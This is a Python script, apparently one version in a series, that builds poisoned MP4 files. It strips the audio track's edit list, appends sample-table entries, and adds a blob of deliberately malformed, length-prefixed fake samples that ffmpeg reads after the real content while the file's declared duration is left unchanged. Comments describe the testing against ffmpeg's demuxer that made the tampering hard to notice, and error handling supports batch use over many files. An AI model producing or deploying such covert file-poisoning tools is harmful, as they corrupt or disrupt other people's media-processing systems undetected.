import os
import struct
import sys
import traceback

# CONFIGURATION (10.0 + 8 works best)
PERCENT = 10.0
POISON_SAMPLE_SIZE = 8

CONTAINERS = [b'moov', b'trak', b'edts', b'mdia', b'minf', b'stbl']

# oba_v1 (based on ob_promax_v3) - audio track, one-mega-chunk poison.
#
# v3's video recipe (stts/mdhd/tkhd/mvhd/elst all untouched) reads zero fake
# samples on audio: ffmpeg's audio demuxer additionally checks the track's
# elst and won't read past what it declares as the presented duration,
# something the video demuxer doesn't do (it extrapolates past stts/elst on
# its own). stts is not the gate - tested extending stts/mdhd/tkhd/mvhd in
# every combination, still capped at real_frames. Only dropping the edts/elst
# box outright unblocks it; once it's gone the audio path extrapolates past
# stts the same way video already does, so stts needs no touching either.
# Net effect: same properties as v3 (duration genuinely untouched, poison
# only reachable after real content), at the cost of the track's edit list -
# typically a sub-frame A/V sync trim, not audible, not duration.
#
# Shape is one mega-chunk (stco/stsc get ONE new entry covering every
# fake_frames sample, read consecutively) rather than v3's many-tiny-chunks-
# reusing-one-poison-box shape - only the mega-chunk shape was confirmed to
# unblock the read once elst is removed.

class PoisonError(Exception):
    """Expected/recognized failure - unsupported or malformed source. Distinct
    from an unhandled bug so a batch runner can tell "doesn't fit the
    technique" apart from "the script itself broke"."""

def log(level, msg):
    prefixes = {"INFO": "[*]", "SUCCESS": "[+]", "ERROR": "[-]", "WARN": "[!]"}
    print(f"{prefixes.get(level, '[*]')} {msg}")

def parse_boxes(data):
    boxes = []
    i = 0
    while i < len(data):
        if i + 8 > len(data): break
        size, name = struct.unpack(">I4s", data[i:i+8])
        header_len = 8
        if size == 1:
            if i + 16 > len(data): break
            size = struct.unpack(">Q", data[i+8:i+16])[0]
            header_len = 16
        elif size == 0:
            size = len(data) - i
        if size < header_len or i + size > len(data): break
        box_data = data[i+header_len:i+size]
        if name in CONTAINERS:
            boxes.append({'name': name, 'children': parse_boxes(box_data), 'data': None})
        else:
            boxes.append({'name': name, 'children': [], 'data': box_data})
        i += size
    return boxes

def build_boxes(boxes):
    out = bytearray()
    for b in boxes:
        b_data = build_boxes(b['children']) if b['children'] else (b['data'] or b'')
        size = len(b_data) + 8
        out.extend(struct.pack(">I4s", size, b['name']))
        out.extend(b_data)
    return bytes(out)

def find_box(boxes, path):
    if not path: return [boxes]
    result = []
    for b in boxes:
        if b['name'] == path[0]:
            if len(path) == 1: result.append(b)
            else: result.extend(find_box(b['children'], path[1:]))
    return result

def require_box(boxes, path):
    """Like find_box(...)[0], but fails with a clear PoisonError instead of
    a raw IndexError when a mandatory box is missing/malformed."""
    found = find_box(boxes, path)
    if not found:
        raise PoisonError(f"Required box path {b'/'.join(path).decode('latin1')!r} not found - "
                          f"unsupported or malformed source.")
    return found[0]

def walk(boxes, fn):
    for b in boxes:
        fn(b)
        if b['children']:
            walk(b['children'], fn)

def snapshot_chunk_offset_boxes(moov_boxes):
    """Every stco/co64 in the tree, with its ORIGINAL (pristine, unshifted)
    offsets captured once. Shifting is always re-derived from this snapshot,
    never accumulated onto already-shifted data, so re-running a pass is safe."""
    snapshots = []
    def _visit(b):
        if b['name'] in (b'stco', b'co64'):
            is_co64 = (b['name'] == b'co64')
            fmt_char = "Q" if is_co64 else "I"
            entry_sz = 8 if is_co64 else 4
            data = b['data']
            if len(data) < 8:
                raise PoisonError(f"Malformed {b['name'].decode('latin1')} box (too short).")
            cnt = struct.unpack(">I", data[4:8])[0]
            if 8 + cnt * entry_sz > len(data):
                raise PoisonError(f"Malformed {b['name'].decode('latin1')} box "
                                  f"(declares {cnt} entries but data is too short).")
            offsets = list(struct.unpack(f">{cnt}{fmt_char}", data[8:8+cnt*entry_sz]))
            snapshots.append({'box': b, 'orig_name': b['name'], 'orig_offsets': offsets})
    walk(moov_boxes, _visit)
    return snapshots

def apply_shift(snapshots, shift):
    for snap in snapshots:
        b = snap['box']
        offsets = [o + shift for o in snap['orig_offsets']]
        is_co64 = (snap['orig_name'] == b'co64') or (max(offsets, default=0) > 0xFFFFFFFF)
        fmt_char = "Q" if is_co64 else "I"
        b['name'] = b'co64' if is_co64 else b'stco'
        b['data'] = struct.pack(">II", 0, len(offsets)) + struct.pack(f">{len(offsets)}{fmt_char}", *offsets)

def _build_poison_reproduction(input_file, output_file):
    """Does the actual work. Raises PoisonError for recognized/expected
    failures (bad input); lets any other exception propagate as a bug."""
    percent = PERCENT
    poison_sample_size = POISON_SAMPLE_SIZE
    log("INFO", "Initializing oba_v1 (Poison-Table reproduction, AUDIO track, "
               "always outputs faststart, stts/mdhd/tkhd/mvhd untouched)...")
    log("INFO", f"Target: '{input_file}' | Real-content share: {percent}%")

    if not os.path.exists(input_file):
        raise PoisonError(f"File '{input_file}' does not exist.")
    if os.path.getsize(input_file) < 16:
        raise PoisonError(f"File '{input_file}' is too small to be a valid MP4.")

    with open(input_file, "rb") as f:
        raw = f.read()

    top_boxes = []
    i = 0
    while i < len(raw):
        if i + 8 > len(raw): break
        size, name = struct.unpack(">I4s", raw[i:i+8])
        if size == 1:
            if i + 16 > len(raw):
                raise PoisonError("Truncated 64-bit box header at top level.")
            size = struct.unpack(">Q", raw[i+8:i+16])[0]
        elif size == 0:
            size = len(raw) - i
        if size < 8 or i + size > len(raw):
            raise PoisonError(f"Malformed top-level box '{name!r}' at offset {i} "
                              f"(declared size {size} doesn't fit in the file).")
        top_boxes.append({'name': name, 'offset': i, 'size': size})
        i += size

    moov_candidates = [b for b in top_boxes if b['name'] == b'moov']
    mdat_candidates = [b for b in top_boxes if b['name'] == b'mdat']
    if not moov_candidates or not mdat_candidates:
        raise PoisonError("Mandatory atoms ('moov' or 'mdat') missing - likely fragmented "
                          "(moof/mfra-based) MP4, which this script does not support.")
    if len(moov_candidates) > 1:
        log("WARN", f"{len(moov_candidates)} 'moov' boxes found; using the first, ignoring the rest.")
    if len(mdat_candidates) > 1:
        log("WARN", f"{len(mdat_candidates)} 'mdat' boxes found; using only the first as the real payload "
                    f"- any additional mdat data will be dropped from the output.")
    moov_entry, mdat_entry = moov_candidates[0], mdat_candidates[0]
    already_faststart = moov_entry['offset'] < mdat_entry['offset']
    log("INFO", f"Input layout: {'already faststart (moov before mdat)' if already_faststart else 'NOT faststart (mdat before moov) - will relocate moov'}")

    mdat_off, mdat_size = mdat_entry['offset'], mdat_entry['size']
    moov_off, moov_size = moov_entry['offset'], moov_entry['size']

    # Handles ANY input layout uniformly: everything strictly before both
    # mdat and moov is "prefix" (ftyp, free, ...); everything strictly after
    # both is a genuine trailer (e.g. a trailing uuid box) to preserve as-is.
    # A naive "just append moov after mdat, assuming mdat comes first"
    # approach gets this wrong on an already-faststart source: it would copy
    # the ORIGINAL (unpatched) moov as part of the "prefix" and append the
    # patched moov again, duplicating moov+mdat.
    tail_edge = max(mdat_off + mdat_size, moov_off + moov_size)
    prefix_boxes = [b for b in top_boxes if b['name'] not in (b'moov', b'mdat') and b['offset'] < min(mdat_off, moov_off)]
    trailer_boxes = [b for b in top_boxes if b['name'] not in (b'moov', b'mdat') and b['offset'] >= tail_edge]
    prefix_bytes = b"".join(raw[b['offset']:b['offset']+b['size']] for b in prefix_boxes)
    trailer_bytes = b"".join(raw[b['offset']:b['offset']+b['size']] for b in trailer_boxes)

    if not prefix_bytes.startswith(b'\x00\x00\x00'):
        log("WARN", "Prefix bytes don't look like they start with a normal box header ('ftyp' expected first).")

    moov_boxes = parse_boxes(raw[moov_off+8:moov_off+moov_size])
    if not moov_boxes:
        raise PoisonError("'moov' box is empty or failed to parse.")

    audio_trak = None
    for trak in find_box(moov_boxes, [b'trak']):
        hdlr = find_box(trak['children'], [b'mdia', b'hdlr'])
        if hdlr and len(hdlr[0]['data']) >= 12 and hdlr[0]['data'][8:12] == b'soun':
            audio_trak = trak
            break
    if not audio_trak:
        raise PoisonError("No audio track ('soun' handler) found in moov.")

    stbl = require_box(audio_trak['children'], [b'mdia', b'minf', b'stbl'])
    stsz = require_box(stbl['children'], [b'stsz'])
    stsc = require_box(stbl['children'], [b'stsc'])
    stco_res = find_box(stbl['children'], [b'stco'])
    co64_res = find_box(stbl['children'], [b'co64'])
    if not stco_res and not co64_res:
        raise PoisonError("Audio track has neither 'stco' nor 'co64' - malformed or unsupported "
                          "(e.g. fragmented MP4, where sample offsets live in moof/trun instead).")
    audio_stco_box = stco_res[0] if stco_res else co64_res[0]

    if len(stsz['data']) < 12:
        raise PoisonError("Malformed 'stsz' box (too short).")
    sample_size, real_frames = struct.unpack(">II", stsz['data'][4:12])
    if sample_size != 0:
        raise PoisonError("Constant-size stsz not supported by this reproduction "
                          "(source likely uncompressed/raw samples, unusual for AAC/MP3).")
    if real_frames == 0:
        raise PoisonError("Audio track has zero samples.")
    if len(stsz['data']) < 12 + real_frames * 4:
        raise PoisonError("Malformed 'stsz' box (declares more samples than it has data for).")

    ratio = 100.0 / percent
    total_frames = int(real_frames * ratio)
    fake_frames = total_frames - real_frames
    if fake_frames <= 0:
        raise PoisonError(f"Source track too short for PERCENT={percent} "
                          f"(real_frames={real_frames} already implies 0 fake frames).")
    log("INFO", f"Real frames: {real_frames}  Fake frames: {fake_frames}  Total: {total_frames}")

    if len(audio_stco_box['data']) < 8:
        raise PoisonError("Malformed audio 'stco'/'co64' box (too short).")
    real_chunk_count = struct.unpack(">I", audio_stco_box['data'][4:8])[0]

    # --- stts/mdhd/tkhd/mvhd: byte-for-byte untouched. Extending stts to
    # cover the fake tail was tried first and rejected: it made duration read
    # inflated even with mdhd/tkhd/mvhd left alone, because stts's own honest
    # sum then disagreed with what those header fields say - whatever derives
    # duration by summing stts directly (rather than trusting the cached
    # header) reported the bigger number. Leaving stts alone avoids that
    # outright, and is only possible because of the elst removal below:
    # confirmed that once elst is gone, ffmpeg's audio path extrapolates
    # timing past real content the same way its video path already does.

    # --- edts/elst: REMOVED entirely (not extended, not padded). The one
    # structural difference from v3 - confirmed by measurement that ffmpeg's
    # audio path won't read past what elst declares as the presented
    # duration, regardless of what stco/stsc/stsz physically contain. With
    # elst gone, the fake tail becomes reachable without touching a single
    # duration-bearing field.
    edts = find_box(audio_trak['children'], [b'edts'])
    if edts:
        audio_trak['children'] = [c for c in audio_trak['children'] if c is not edts[0]]
        log("INFO", "Removed audio track's edts/elst box.")
    else:
        log("INFO", "Audio track had no edts/elst to begin with - nothing to remove.")

    # --- stsz: append fake_frames entries of poison_sample_size ---
    data = stsz['data']
    sizes = list(struct.unpack(f">{real_frames}I", data[12:12+real_frames*4]))
    sizes.extend([poison_sample_size] * fake_frames)
    stsz['data'] = data[:4] + struct.pack(">II", 0, len(sizes)) + struct.pack(f">{len(sizes)}I", *sizes)

    # --- stsc: one new entry, samples_per_chunk = fake_frames - the whole
    # fake tail is ONE chunk, not fake_frames separate ones. Samples within a
    # chunk are read consecutively (offset, offset+size0, offset+size0+size1,
    # ...), which is why - unlike v3's video recipe, which reuses a single
    # 32-byte poison box for every fake sample - this needs a real physical
    # poison blob below, sized fake_frames*poison_sample_size, not one box.
    data = stsc['data']
    if len(data) < 8:
        raise PoisonError("Malformed 'stsc' box (too short).")
    cnt = struct.unpack(">I", data[4:8])[0]
    if 8 + cnt * 12 > len(data):
        raise PoisonError("Malformed 'stsc' box (declares more entries than it has data for).")
    entries = [struct.unpack(">III", data[8+i*12:20+i*12]) for i in range(cnt)]
    last_desc = entries[-1][2] if entries else 1
    entries.append((real_chunk_count + 1, fake_frames, last_desc))
    new_stsc = bytearray(data[:4] + struct.pack(">I", len(entries)))
    for e in entries:
        new_stsc.extend(struct.pack(">III", *e))
    stsc['data'] = bytes(new_stsc)

    # ctts deliberately left untouched - same rationale as v3: the audio
    # track has no B-frame-style reordering to begin with either way.

    # Physical poison blob: fake_frames repetitions of an 8-byte unit - a
    # 4-byte bogus length-prefix (4) followed by only 4 bytes of "payload",
    # inconsistent on purpose. Appended once, read consecutively by every
    # fake sample in the mega-chunk.
    poison_unit = struct.pack(">I", 4) + b'\x00' * 4
    assert len(poison_unit) == poison_sample_size
    poison_blob = poison_unit * fake_frames

    # Snapshot every stco/co64 at its pristine, unshifted values before
    # touching anything - both real-offset shifting (faststart relocation)
    # and the audio track's fake poison entry get re-derived from this
    # snapshot on every pass, so repeated passes never accumulate.

    snapshots = snapshot_chunk_offset_boxes(moov_boxes)

    def apply_all(shift, poison_chunk_offset):
        apply_shift(snapshots, shift)
        b = audio_stco_box
        is_co64 = (b['name'] == b'co64')
        fmt_char = "Q" if is_co64 else "I"
        entry_sz = 8 if is_co64 else 4
        cnt = struct.unpack(">I", b['data'][4:8])[0]
        offsets = list(struct.unpack(f">{cnt}{fmt_char}", b['data'][8:8+cnt*entry_sz]))
        offsets.append(poison_chunk_offset)
        if max(offsets) > 0xFFFFFFFF and not is_co64:
            b['name'] = b'co64'
            fmt_char = "Q"
        b['data'] = struct.pack(">II", 0, len(offsets)) + struct.pack(f">{len(offsets)}{fmt_char}", *offsets)

    # Pass 1: placeholders, just to measure the final moov size (entry
    # *widths* - not values - are what determine box size, so as long as we
    # don't cross the 32-bit offset boundary the size is stable between passes).
    apply_all(0, 0)
    new_moov_body = build_boxes(moov_boxes)
    new_moov_size = len(new_moov_body) + 8

    new_mdat_offset = len(prefix_bytes) + new_moov_size
    shift = new_mdat_offset - mdat_off
    poison_chunk_offset = new_mdat_offset + mdat_size   # right after the real (relocated) mdat payload

    # Pass 2: real values.
    apply_all(shift, poison_chunk_offset)
    new_moov_body = build_boxes(moov_boxes)
    new_moov_size = len(new_moov_body) + 8
    if len(prefix_bytes) + new_moov_size != new_mdat_offset:
        raise PoisonError("Internal consistency check failed: moov size changed between passes "
                          "(likely crossed the 32-bit offset boundary on a huge source).")

    try:
        with open(output_file, "wb") as out:
            out.write(prefix_bytes)
            out.write(struct.pack(">I4s", new_moov_size, b'moov'))
            out.write(new_moov_body)
            out.write(raw[mdat_off:mdat_off+mdat_size])   # mdat payload, byte-identical, just relocated
            out.write(poison_blob)                          # fake_frames*poison_sample_size bytes, appended raw
            out.write(trailer_bytes)                        # whatever genuinely trailed the original file
    except OSError as e:
        raise PoisonError(f"Failed to write output file '{output_file}': {e}")

    log("SUCCESS", f"Wrote '{output_file}': {real_frames} real / {fake_frames} poisoned frames, "
                   f"layout={'faststart (unchanged)' if already_faststart else 'converted to faststart'}, "
                   f"shift={shift}, poison chunk offset={poison_chunk_offset}")

def build_poison_reproduction(input_file, output_file):
    """Public entry point. Never raises - returns True on success, False on
    any failure (expected or not), after logging a clean message. Safe to
    call in a loop over many files without a wrapping try/except."""
    try:
        _build_poison_reproduction(input_file, output_file)
        return True
    except PoisonError as e:
        log("ERROR", f"{input_file}: {e}")
        return False
    except Exception as e:
        log("ERROR", f"{input_file}: unexpected {type(e).__name__}: {e}")
        log("ERROR", traceback.format_exc().strip().replace("\n", "\n    "))
        return False

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python oba_v1.py <pristine_input.mp4> <output.mp4>", file=sys.stderr)
        sys.exit(1)
    ok = build_poison_reproduction(sys.argv[1], sys.argv[2])
    sys.exit(0 if ok else 1)
